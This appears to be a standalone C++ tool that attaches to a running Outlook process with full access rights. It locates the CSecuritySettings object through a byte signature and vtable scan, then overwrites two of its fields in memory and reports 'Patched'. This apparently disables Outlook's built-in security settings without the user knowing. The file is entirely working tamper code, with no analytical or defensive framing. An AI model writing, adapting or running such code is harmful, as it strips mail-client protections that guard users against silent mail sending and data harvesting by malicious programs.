#include <windows.h>
#include <tlhelp32.h>
#include <iostream>
#include <vector>
#include <Psapi.h>

/**
 * This will point to the following assembly inside of the CSecuritySettings class constructor:
 * lea rax, ??_7CSecuritySettings@@6BIOlkSecuritySettings@@@
 * mov [rdi], rax
 * lea rax, ??_7CSecuritySettings@@6BCObjRefCountImpl@@@
 * mov [rdi+8], rax
 *
 * So we will later combine these vtables to scan for the class address.
 */
#define OUTLOOK_CSECURITYSETTINGS_SIG   "\x48\x8D\x05\xCC\xCC\xCC\xCC\x48\x89\x07\x48\x8D\x05\xCC\xCC\xCC\xCC\x48\x89\x47\x08\x33\xC0\x48\x89\x47\x58\x48\x89\x47\x60\x48\x89\x87\xC0\x00\x00\x00"
#define OUTLOOK_CSECURITYSETTINGS_MASK  "xxx????xxxxxx????xxxxxxxxxxxxxxxxxxxxx"

DWORD get_pid(const std::wstring& proc_name) {
    DWORD pid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe;
        pe.dwSize = sizeof(pe);
        if (Process32FirstW(snap, &pe)) {
            do {
                if (proc_name == pe.szExeFile) {
                    pid = pe.th32ProcessID;
                    break;
                }
            } while (Process32NextW(snap, &pe));
        }
        CloseHandle(snap);
    }
    return pid;
}

uintptr_t get_module_info(DWORD pid, const std::wstring& mod_name, DWORD& mod_size) {
    uintptr_t base = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap != INVALID_HANDLE_VALUE) {
        MODULEENTRY32W me;
        me.dwSize = sizeof(me);
        if (Module32FirstW(snap, &me)) {
            do {
                if (mod_name == me.szModule) {
                    base = (uintptr_t)me.modBaseAddr;
                    mod_size = me.modBaseSize;
                    break;
                }
            } while (Module32NextW(snap, &me));
        }
        CloseHandle(snap);
    }
    return base;
}

uintptr_t find_bytes(const std::vector<uint8_t>& mem, const char* pattern, const char* mask) {
    const size_t pattern_len = strlen(mask);
    const size_t mask_len = mem.size();

    for (size_t i = 0; i < mask_len - pattern_len; i++) {
        bool match = true;
        for (size_t j = 0; j < pattern_len; j++) {
            if (mask[j] != '?' && mem[i + j] != (uint8_t)pattern[j]) {
                match = false;
                break;
            }
        }
        if (match)
            return i;
    }
    return 0;
}

int main() {
    const DWORD pid = get_pid(L"OUTLOOK.EXE");
    if (!pid)
        return 1;

    const HANDLE proc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!proc)
        return 1;

    DWORD mod_size = 0;
    uintptr_t mod_base = get_module_info(pid, L"OLMAPI32.DLL", mod_size);
    if (!mod_base || !mod_size) {
        CloseHandle(proc);
        return 1;
    }

    std::cout << "olmapi32.dll module base: 0x" << std::hex << mod_base << std::endl;

    std::vector<uint8_t> dump(mod_size);
    SIZE_T bytes_read = 0;
    if (!ReadProcessMemory(proc, (LPCVOID)mod_base, dump.data(), mod_size, &bytes_read)) {
        CloseHandle(proc);
        return 1;
    }

    // Sig for CSecuritySettings::ctor vtable setup
    const char* sig = OUTLOOK_CSECURITYSETTINGS_SIG;
    const char* mask = OUTLOOK_CSECURITYSETTINGS_MASK;

    const uintptr_t ctor_offset = find_bytes(dump, sig, mask);
    if (!ctor_offset) {
        CloseHandle(proc);
        return 1;
    }

    const uintptr_t match_addr = mod_base + ctor_offset;

    // Find vtable 1
    int32_t rel_1 = 0;
    memcpy(&rel_1, &dump[ctor_offset + 3], sizeof(int32_t));
    const uintptr_t vt_1 = match_addr + 7 + rel_1;

    // Find vtable 2
    int32_t rel_2 = 0;
    memcpy(&rel_2, &dump[ctor_offset + 13], sizeof(int32_t));
    const uintptr_t vt_2 = (match_addr + 10) + 7 + rel_2;

    std::cout << "VTable 1 (IOlkSecuritySettings): 0x" << std::hex << vt_1 << "\n";
    std::cout << "VTable 2 (CObjRefCountImpl): 0x" << std::hex << vt_2 << "\n";

    // Combine both so we can scan for CSecuritySettings
    uint8_t target_sig[16];
    memcpy(target_sig, &vt_1, 8);
    memcpy(target_sig + 8, &vt_2, 8);

    // Scan for CSecuritySettings using the vtable ptrs
    // The start of CSecuritySettings will always point to
    // IOlkSecuritySettings first and then IOlkSecuritySettings right after it
    MEMORY_BASIC_INFORMATION mbi{};
    uintptr_t cursor = 0;
    uintptr_t security_settings_object_addr = 0;

    while (VirtualQueryEx(proc, (LPCVOID)cursor, &mbi, sizeof(mbi))) {
        if (mbi.State == MEM_COMMIT && mbi.Type == MEM_PRIVATE && (mbi.Protect & PAGE_READWRITE)) {
            std::vector<uint8_t> heap(mbi.RegionSize);
            if (ReadProcessMemory(proc, mbi.BaseAddress, heap.data(), mbi.RegionSize, &bytes_read)) {
                for (size_t i = 0; i + 16 <= bytes_read; i += 8) {
                    if (memcmp(heap.data() + i, target_sig, 16) == 0) {
                        security_settings_object_addr = (uintptr_t)mbi.BaseAddress + i;
                        goto done_scanning;
                    }
                }
            }
        }
        cursor += mbi.RegionSize;
    }

done_scanning:
    if (!security_settings_object_addr) {
        CloseHandle(proc);
        return 1;
    }

    std::cout << "CSecuritySettings: 0x" << std::hex << security_settings_object_addr << "\n";

    DWORD new_val = 1;
    SIZE_T num_bytes_written = 0;

    WriteProcessMemory(proc, (LPVOID)(security_settings_object_addr + 0x78), &new_val, 4, &num_bytes_written);
    WriteProcessMemory(proc, (LPVOID)(security_settings_object_addr + 0x74), &new_val, 4, &num_bytes_written);

    std::cout << "Patched\n";

    CloseHandle(proc);
    return 0;
}
